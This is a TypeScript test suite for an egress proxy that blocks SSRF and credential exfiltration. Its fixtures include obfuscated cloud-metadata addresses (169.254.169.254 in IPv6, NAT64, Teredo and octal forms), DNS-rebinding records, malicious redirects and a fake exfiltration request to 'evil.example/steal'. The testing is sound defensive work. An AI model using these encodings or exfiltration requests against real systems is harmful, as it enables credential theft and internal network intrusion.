// @effect-diagnostics nodeBuiltinImport:off
import * as NodeHttp from "node:http";
import * as NodeNet from "node:net";
import type * as NodeOS from "node:os";

import { describe, expect, it } from "vite-plus/test";

import {
  createCredentialPlaceholder,
  extractAuthorizedMcpEndpoints,
  matchesAllowedHost,
  ResolvedAddressGuard,
  startRemoteEgressProxy,
  type DnsLookupFn,
} from "./RemoteEgressProxy.ts";

function fakeInterfaces(
  entries: ReadonlyArray<{ readonly address: string; readonly family: "IPv4" | "IPv6" }>,
): () => NodeJS.Dict<Array<NodeOS.NetworkInterfaceInfo>> {
  return () => ({
    eth0: entries.map((entry) => ({
      address: entry.address,
      netmask: entry.family === "IPv4" ? "255.255.255.0" : "ffff:ffff:ffff:ffff::",
      family: entry.family,
      mac: "00:00:00:00:00:00",
      internal: false,
      cidr: `${entry.address}/${entry.family === "IPv4" ? 24 : 64}`,
      ...(entry.family === "IPv6" ? { scopeid: 0 } : {}),
    })) as Array<NodeOS.NetworkInterfaceInfo>,
  });
}

function httpProxyRequest(input: {
  readonly proxyPort: number;
  readonly targetUrl: string;
  readonly method?: string;
  readonly headers?: Record<string, string>;
}): Promise<{
  readonly statusCode: number;
  readonly headers: NodeHttp.IncomingHttpHeaders;
  readonly body: string;
}> {
  return new Promise((resolve, reject) => {
    const req = NodeHttp.request(
      {
        host: "127.0.0.1",
        port: input.proxyPort,
        method: input.method ?? "GET",
        path: input.targetUrl,
        headers: input.headers,
      },
      (res) => {
        let body = "";
        res.setEncoding("utf8");
        res.on("data", (chunk) => {
          body += chunk;
        });
        res.on("end", () => {
          resolve({
            statusCode: res.statusCode ?? 0,
            headers: res.headers,
            body,
          });
        });
      },
    );
    req.on("error", reject);
    req.end();
  });
}

function sendConnectRequest(input: {
  readonly proxyPort: number;
  readonly authority: string;
  readonly headers?: Record<string, string>;
  readonly tunnelPayload?: string;
}): Promise<{
  readonly statusCode: number;
  readonly headers: NodeHttp.IncomingHttpHeaders;
  readonly tunnelResponse: string;
}> {
  return new Promise((resolve, reject) => {
    const req = NodeHttp.request({
      host: "127.0.0.1",
      port: input.proxyPort,
      method: "CONNECT",
      path: input.authority,
      headers: input.headers,
    });
    req.on("connect", (res, socket) => {
      const statusCode = res.statusCode ?? 0;
      if (statusCode !== 200 || input.tunnelPayload === undefined) {
        socket.destroy();
        resolve({ statusCode, headers: res.headers, tunnelResponse: "" });
        return;
      }
      let tunnelResponse = "";
      socket.setEncoding("utf8");
      socket.on("data", (chunk) => {
        tunnelResponse += chunk;
      });
      socket.on("end", () => {
        resolve({ statusCode, headers: res.headers, tunnelResponse });
      });
      socket.on("error", reject);
      socket.write(input.tunnelPayload);
    });
    req.on("error", reject);
    req.end();
  });
}

describe("ResolvedAddressGuard", () => {
  it("unconditionally blocks cloud metadata IPs, hostnames, link-local, and unpacked IPv6 transition addresses even with allowPrivateNetworks", async () => {
    const guard = new ResolvedAddressGuard({
      allowPrivateNetworks: true,
      getNetworkInterfaces: fakeInterfaces([]),
      lookup: async () => [{ address: "198.51.100.10", family: 4 }],
    });

    const blockedTargets: ReadonlyArray<readonly [string, number, string]> = [
      ["169.254.169.254", 80, "cloud-metadata-ipv4"],
      ["169.254.170.2", 80, "cloud-metadata-ipv4"],
      ["192.0.0.192", 80, "oracle-cloud-metadata-ipv4"],
      ["fd00:c1::a9fe:a9fe", 80, "oracle-cloud-metadata-ipv6"],
      ["fd00:ec2::254", 80, "aws-cloud-metadata-ipv6"],
      ["fd20:ce::254", 80, "gcp-cloud-metadata-ipv6"],
      ["100.100.100.200", 80, "alibaba-cloud-metadata-ipv4"],
      ["metadata.google.internal", 80, "cloud-metadata-hostname"],
      ["sub.metadata.google.internal", 80, "cloud-metadata-hostname"],
      ["169.254.10.20", 80, "link-local-ipv4"],
      ["fe80::1", 80, "link-local-ipv6"],
      ["0.0.0.0", 80, "unspecified-ipv4"],
      ["::", 80, "unspecified-ipv6"],
      ["::ffff:169.254.169.254", 80, "ipv4-mapped-ipv6:cloud-metadata-ipv4"],
      ["::ffff:192.0.0.192", 80, "ipv4-mapped-ipv6:oracle-cloud-metadata-ipv4"],
      ["::ffff:c000:c0", 80, "ipv4-mapped-ipv6:oracle-cloud-metadata-ipv4"],
      ["64:ff9b::169.254.169.254", 80, "nat64:cloud-metadata-ipv4"],
      ["64:ff9b::192.0.0.192", 80, "nat64:oracle-cloud-metadata-ipv4"],
      ["64:ff9b::100.100.100.200", 80, "nat64:alibaba-cloud-metadata-ipv4"],
      ["64:ff9b::127.0.0.1", 80, "nat64:loopback-port-not-allowed"],
      ["64:ff9b:1::198.51.100.10", 80, "nat64-local-disallowed"],
      // 6to4 encoding 169.254.169.254 and 192.0.0.192
      ["2002:a9fe:a9fe::1", 80, "6to4:cloud-metadata-ipv4"],
      ["2002:c000:00c0::1", 80, "6to4:oracle-cloud-metadata-ipv4"],
      ["2002:7f00:0001::1", 80, "6to4:loopback-port-not-allowed"],
      // Teredo (RFC 4380) inverted client IPv4: ~0x56015601 = 169.254.169.254, ~0x3fffff3f = 192.0.0.192, ~0x80fffffe = 127.0.0.1
      ["2001:0000:4136:e378:8000:63bf:5601:5601", 80, "teredo-client:cloud-metadata-ipv4"],
      ["2001:0000:4136:e378:8000:63bf:3fff:ff3f", 80, "teredo-client:oracle-cloud-metadata-ipv4"],
      ["2001:0000:0000:0000:0000:ffff:80ff:fffe", 80, "teredo-client:loopback-port-not-allowed"],
      // Non-canonical numeric IPv4 obfuscation
      ["2852039166", 80, "non-canonical-numeric-ipv4"],
      ["0xa9fea9fe", 80, "non-canonical-numeric-ipv4"],
      ["0251.0376.0251.0376", 80, "non-canonical-numeric-ipv4"],
      ["127.1", 80, "non-canonical-numeric-ipv4"],
      ["fe80::1%eth0", 80, "ipv6-zone-id-disallowed"],
    ];

    for (const [host, port, expectedReason] of blockedTargets) {
      const decision = await guard.resolveAndValidate(host, port);
      expect(decision.allowed, `${host} should be blocked`).toBe(false);
      if (!decision.allowed) {
        expect(decision.reason, `${host} reason mismatch`).toBe(expectedReason);
      }
    }

    // NAT64 wrapping a public RFC 5737 IPv4 address is allowed.
    const nat64Public = await guard.resolveAndValidate("64:ff9b::198.51.100.20", 443);
    expect(nat64Public.allowed).toBe(true);
  });

  it("enforces session-scoped loopback ports, blocks DNS rebinding to loopback/metadata, and blocks host NIC addresses", async () => {
    const dnsRecords: Record<
      string,
      ReadonlyArray<{ readonly address: string; readonly family: 4 | 6 }>
    > = {
      "api.public.example": [{ address: "198.51.100.42", family: 4 }],
      "rebind-loopback.example": [{ address: "127.0.0.1", family: 4 }],
      "mixed-oracle.example": [
        { address: "198.51.100.42", family: 4 },
        { address: "192.0.0.192", family: 4 },
      ],
      "mixed-oracle-v6.example": [
        { address: "198.51.100.42", family: 4 },
        { address: "fd00:c1::a9fe:a9fe", family: 6 },
      ],
      "host-nic.example": [{ address: "203.0.113.55", family: 4 }],
      localhost: [{ address: "127.0.0.1", family: 4 }],
    };

    const guard = new ResolvedAddressGuard({
      allowedLoopbackPorts: [43123],
      getNetworkInterfaces: fakeInterfaces([
        { address: "203.0.113.55", family: "IPv4" },
        { address: "2001:db8::55", family: "IPv6" },
      ]),
      lookup: async (host) => dnsRecords[host] ?? [],
    });

    expect((await guard.resolveAndValidate("api.public.example", 443)).allowed).toBe(true);
    expect((await guard.resolveAndValidate("127.0.0.1", 43123)).allowed).toBe(true);
    expect((await guard.resolveAndValidate("localhost", 43123)).allowed).toBe(true);
    expect((await guard.resolveAndValidate("::1", 43123)).allowed).toBe(true);

    // Other loopback ports and non-canonical 127.x addresses stay blocked.
    expect((await guard.resolveAndValidate("127.0.0.1", 6379)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("localhost", 6379)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("::1", 6379)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("127.0.0.53", 43123)).allowed).toBe(false);

    // External hostname resolving to loopback is blocked even on an allowed loopback port.
    expect((await guard.resolveAndValidate("rebind-loopback.example", 43123)).allowed).toBe(false);

    // Any blocked IP in a multi-record DNS answer rejects the entire request.
    expect((await guard.resolveAndValidate("mixed-oracle.example", 443)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("mixed-oracle-v6.example", 443)).allowed).toBe(false);

    // Host NIC addresses (direct, DNS, IPv6, and IPv4-mapped/NAT64 unpacked) are blocked.
    expect((await guard.resolveAndValidate("203.0.113.55", 443)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("host-nic.example", 443)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("2001:db8::55", 443)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("::ffff:203.0.113.55", 443)).allowed).toBe(false);
    expect((await guard.resolveAndValidate("64:ff9b::203.0.113.55", 443)).allowed).toBe(false);
  });

  it("matches allowed hosts strictly and extracts port-qualified MCP NO_PROXY entries", () => {
    expect(matchesAllowedHost("api.openai.com", ["api.openai.com"])).toBe(true);
    expect(matchesAllowedHost("API.OPENAI.COM.", ["api.openai.com"])).toBe(true);
    expect(matchesAllowedHost("api.openai.com.evil.example", ["api.openai.com"])).toBe(false);
    expect(matchesAllowedHost("sub.openai.com", ["*.openai.com"])).toBe(true);
    expect(matchesAllowedHost("openai.com", ["*.openai.com"])).toBe(false);
    expect(matchesAllowedHost("evilopenai.com", ["*.openai.com"])).toBe(false);
    expect(matchesAllowedHost("anything.example", ["*"])).toBe(false);

    const extracted = extractAuthorizedMcpEndpoints([
      "http://127.0.0.1:43123/mcp",
      "http://localhost:43123/mcp",
    ]);
    expect(extracted.loopbackPorts).toEqual([43123]);
    expect(extracted.noProxyEntries).toEqual(["127.0.0.1:43123", "localhost:43123"]);
  });
});

describe("RemoteEgressProxy HTTP/CONNECT placeholder substitution and redirects", () => {
  it("substitutes placeholders only on allowlisted hosts, blocks cross-host/unknown/revoked/placement/redirect bypasses, and scrubs reflected secrets", async () => {
    const receivedRequests: Array<{
      readonly url: string;
      readonly headers: NodeHttp.IncomingHttpHeaders;
    }> = [];
    const upstreamServer = NodeHttp.createServer((req, res) => {
      receivedRequests.push({ url: req.url ?? "", headers: req.headers });
      if (req.url === "/redirect-evil") {
        res.writeHead(302, { location: "http://evil.example/steal" });
        res.end();
        return;
      }
      if (req.url === "/redirect-proto-relative") {
        res.writeHead(302, { location: "//evil.example/steal" });
        res.end();
        return;
      }
      if (req.url === "/redirect-metadata") {
        res.writeHead(302, { location: "http://192.0.0.192/opc/v2/instance/" });
        res.end();
        return;
      }
      if (req.url === "/redirect-same-host") {
        res.writeHead(302, { location: "/v2/final" });
        res.end();
        return;
      }
      if (req.url === "/echo-secret") {
        res.writeHead(200, {
          "content-type": "text/plain",
          "x-reflected-auth": String(req.headers.authorization ?? ""),
        });
        res.end("ok");
        return;
      }
      res.writeHead(200, { "content-type": "application/json" });
      res.end(
        JSON.stringify({
          url: req.url,
          auth: req.headers.authorization,
          key: req.headers["x-api-key"],
        }),
      );
    });
    await new Promise<void>((resolve) => upstreamServer.listen(0, "127.0.0.1", () => resolve()));
    const upstreamPort = (upstreamServer.address() as { port: number }).port;

    // Bind mock hostnames to loopback for local test delivery, while guard checks host allowlist + SSRF.
    const bearerPlaceholder = createCredentialPlaceholder("openai");
    const headerPlaceholder = createCredentialPlaceholder("anthropic");
    const queryPlaceholder = createCredentialPlaceholder("gemini");
    const unknownPlaceholder = createCredentialPlaceholder("unknown");

    // Note: use a second proxy test below for non-loopback pinned DNS; here we allow upstreamPort on localhost
    // and test host-matching via a custom proxy bound to upstreamPort via upstreamHttpProxy.
    const upstreamForwardProxy = NodeHttp.createServer((req, res) => {
      const parsed = new URL(req.url ?? "http://invalid/");
      const forwardReq = NodeHttp.request(
        {
          host: "127.0.0.1",
          port: upstreamPort,
          method: req.method,
          path: `${parsed.pathname}${parsed.search}`,
          headers: req.headers,
        },
        (forwardRes) => {
          res.writeHead(forwardRes.statusCode ?? 502, forwardRes.headers);
          forwardRes.pipe(res);
        },
      );
      req.pipe(forwardReq);
    });
    await new Promise<void>((resolve) =>
      upstreamForwardProxy.listen(0, "127.0.0.1", () => resolve()),
    );
    const upstreamProxyPort = (upstreamForwardProxy.address() as { port: number }).port;

    const lookup: DnsLookupFn = async (hostname) => {
      if (hostname === "api.allowed.example" || hostname === "evil.example") {
        return [{ address: "198.51.100.77", family: 4 }];
      }
      return [];
    };

    const proxy = await startRemoteEgressProxy({
      lookup,
      getNetworkInterfaces: fakeInterfaces([]),
      upstreamHttpProxy: `http://127.0.0.1:${upstreamProxyPort}`,
      credentials: [
        {
          placeholder: bearerPlaceholder,
          realValue: "sk-real-openai-secret",
          allowedHosts: ["api.allowed.example"],
          placement: "authorization-bearer",
        },
        {
          placeholder: headerPlaceholder,
          realValue: "sk-ant-real-secret",
          allowedHosts: ["*.allowed.example"],
          placement: { type: "header", name: "x-api-key" },
        },
        {
          placeholder: queryPlaceholder,
          realValue: "AIza-real-secret",
          allowedHosts: ["api.allowed.example"],
          placement: { type: "query", name: "key" },
        },
      ],
    });

    try {
      const proxyPort = proxy.port!;

      // 1. Authorized Bearer + header + query substitution reaches upstream with real values,
      //    while any reflected real credential in the response body is scrubbed back to placeholders.
      const okBearer = await httpProxyRequest({
        proxyPort,
        targetUrl: `http://api.allowed.example/v1/models?key=${queryPlaceholder}`,
        headers: {
          authorization: `Bearer ${bearerPlaceholder}`,
          "x-api-key": headerPlaceholder,
        },
      });
      expect(okBearer.statusCode).toBe(200);
      expect(receivedRequests[0]?.headers.authorization).toBe("Bearer sk-real-openai-secret");
      expect(receivedRequests[0]?.headers["x-api-key"]).toBe("sk-ant-real-secret");
      expect(receivedRequests[0]?.url).toBe("/v1/models?key=AIza-real-secret");
      expect(okBearer.body).not.toContain("sk-real-openai-secret");
      expect(okBearer.body).not.toContain("sk-ant-real-secret");
      expect(okBearer.body).not.toContain("AIza-real-secret");
      expect(okBearer.body).toContain(bearerPlaceholder);

      // 2. Reflected real credential in response headers is scrubbed back to placeholder.
      const scrubbed = await httpProxyRequest({
        proxyPort,
        targetUrl: "http://api.allowed.example/echo-secret",
        headers: { authorization: `Bearer ${bearerPlaceholder}` },
      });
      expect(scrubbed.statusCode).toBe(200);
      expect(scrubbed.headers["x-reflected-auth"]).toBe(`Bearer ${bearerPlaceholder}`);
      expect(String(scrubbed.headers["x-reflected-auth"])).not.toContain("sk-real-openai-secret");

      const countBeforeDenied = receivedRequests.length;

      // 3. Cross-host exfiltration attempt -> 403, upstream never contacted.
      const crossHost = await httpProxyRequest({
        proxyPort,
        targetUrl: "http://evil.example/steal",
        headers: { authorization: `Bearer ${bearerPlaceholder}` },
      });
      expect(crossHost.statusCode).toBe(403);
      expect(crossHost.body).not.toContain("sk-real-openai-secret");

      // 4. Placement mismatch (header placeholder placed in query or wrong header) -> 403.
      const wrongHeader = await httpProxyRequest({
        proxyPort,
        targetUrl: "http://api.allowed.example/v1/models",
        headers: { "x-exfil": headerPlaceholder },
      });
      expect(wrongHeader.statusCode).toBe(403);

      const inPath = await httpProxyRequest({
        proxyPort,
        targetUrl: `http://api.allowed.example/v1/${bearerPlaceholder}`,
      });
      expect(inPath.statusCode).toBe(403);

      // 5. Unknown placeholder -> 403.
      const unknownResp = await httpProxyRequest({
        proxyPort,
        targetUrl: "http://api.allowed.example/v1/models",
        headers: { authorization: `Bearer ${unknownPlaceholder}` },
      });
      expect(unknownResp.statusCode).toBe(403);

      // 6. SSRF targets blocked BEFORE touching upstream proxy.
      for (const ssrfUrl of [
        "http://192.0.0.192/opc/v2/instance/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[fd00:c1::a9fe:a9fe]/opc/v2/instance/",
        "http://[64:ff9b::169.254.169.254]/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://127.0.0.1:6379/",
      ]) {
        const resp = await httpProxyRequest({ proxyPort, targetUrl: ssrfUrl });
        expect(resp.statusCode, `${ssrfUrl} should fail closed with 403`).toBe(403);
      }

      // None of the denied requests above ever reached the upstream server.
      expect(receivedRequests.length).toBe(countBeforeDenied);

      // 7. 3xx redirect to non-allowlisted host, protocol-relative evil host, or metadata IP -> 403.
      for (const redirectPath of [
        "/redirect-evil",
        "/redirect-proto-relative",
        "/redirect-metadata",
      ]) {
        const resp = await httpProxyRequest({
          proxyPort,
          targetUrl: `http://api.allowed.example${redirectPath}`,
          headers: { authorization: `Bearer ${bearerPlaceholder}` },
        });
        expect(resp.statusCode, `${redirectPath} should be blocked with 403`).toBe(403);
        expect(resp.body).not.toContain("sk-real-openai-secret");
      }

      // 8. 3xx redirect to same allowlisted host passes through.
      const sameHostRedirect = await httpProxyRequest({
        proxyPort,
        targetUrl: "http://api.allowed.example/redirect-same-host",
        headers: { authorization: `Bearer ${bearerPlaceholder}` },
      });
      expect(sameHostRedirect.statusCode).toBe(302);
      expect(sameHostRedirect.headers.location).toBe("/v2/final");

      // 9. Revoked placeholder fails closed with 403 even on previously allowed host.
      expect(proxy.revokeCredential(bearerPlaceholder)).toBe(true);
      const afterRevoke = await httpProxyRequest({
        proxyPort,
        targetUrl: "http://api.allowed.example/v1/models",
        headers: { authorization: `Bearer ${bearerPlaceholder}` },
      });
      expect(afterRevoke.statusCode).toBe(403);
    } finally {
      await proxy.close();
      await new Promise<void>((resolve) => upstreamForwardProxy.close(() => resolve()));
      await new Promise<void>((resolve) => upstreamServer.close(() => resolve()));
    }
  });

  it("enforces SSRF guard on CONNECT tunnels and bypasses upstream proxy for authorized session loopback MCP ports", async () => {
    const mcpServer = NodeNet.createServer((socket) => {
      socket.once("data", () => {
        socket.end("MCP_TUNNEL_OK");
      });
    });
    await new Promise<void>((resolve) => mcpServer.listen(0, "127.0.0.1", () => resolve()));
    const mcpPort = (mcpServer.address() as { port: number }).port;

    const forbiddenLoopbackServer = NodeNet.createServer((socket) => {
      socket.end("SHOULD_NOT_REACH");
    });
    await new Promise<void>((resolve) =>
      forbiddenLoopbackServer.listen(0, "127.0.0.1", () => resolve()),
    );
    const forbiddenPort = (forbiddenLoopbackServer.address() as { port: number }).port;

    let upstreamConnectCount = 0;
    const upstreamProxy = NodeHttp.createServer();
    upstreamProxy.on("connect", (_req, clientSocket) => {
      upstreamConnectCount += 1;
      clientSocket.end("HTTP/1.1 502 Bad Gateway\r\n\r\n");
    });
    await new Promise<void>((resolve) => upstreamProxy.listen(0, "127.0.0.1", () => resolve()));
    const upstreamProxyPort = (upstreamProxy.address() as { port: number }).port;

    const placeholder = createCredentialPlaceholder("connect");
    const proxy = await startRemoteEgressProxy({
      allowedLoopbackPorts: [mcpPort],
      upstreamHttpsProxy: `http://127.0.0.1:${upstreamProxyPort}`,
      getNetworkInterfaces: fakeInterfaces([]),
      credentials: [
        {
          placeholder,
          realValue: "secret-connect-val",
          allowedHosts: ["api.allowed.example"],
          placement: "authorization-bearer",
        },
      ],
    });

    try {
      const proxyPort = proxy.port!;

      // Authorized session loopback port works and bypasses upstreamHttpsProxy directly.
      const allowedConnect = await sendConnectRequest({
        proxyPort,
        authority: `127.0.0.1:${mcpPort}`,
        tunnelPayload: "PING",
      });
      expect(allowedConnect.statusCode).toBe(200);
      expect(allowedConnect.tunnelResponse).toBe("MCP_TUNNEL_OK");
      expect(upstreamConnectCount).toBe(0);

      // Unauthorized loopback port, cloud metadata, and placeholder in CONNECT headers are rejected with 403.
      for (const authority of [
        `127.0.0.1:${forbiddenPort}`,
        "192.0.0.192:80",
        "169.254.169.254:80",
        "[fd00:c1::a9fe:a9fe]:80",
        "[64:ff9b::169.254.169.254]:80",
      ]) {
        const denied = await sendConnectRequest({ proxyPort, authority });
        expect(denied.statusCode, `CONNECT ${authority} should be 403`).toBe(403);
      }

      const placeholderInConnect = await sendConnectRequest({
        proxyPort,
        authority: `127.0.0.1:${mcpPort}`,
        headers: { "proxy-authorization": `Bearer ${placeholder}` },
      });
      expect(placeholderInConnect.statusCode).toBe(403);
      expect(upstreamConnectCount).toBe(0);
    } finally {
      await proxy.close();
      await new Promise<void>((resolve) => upstreamProxy.close(() => resolve()));
      await new Promise<void>((resolve) => mcpServer.close(() => resolve()));
      await new Promise<void>((resolve) => forbiddenLoopbackServer.close(() => resolve()));
    }
  });
});
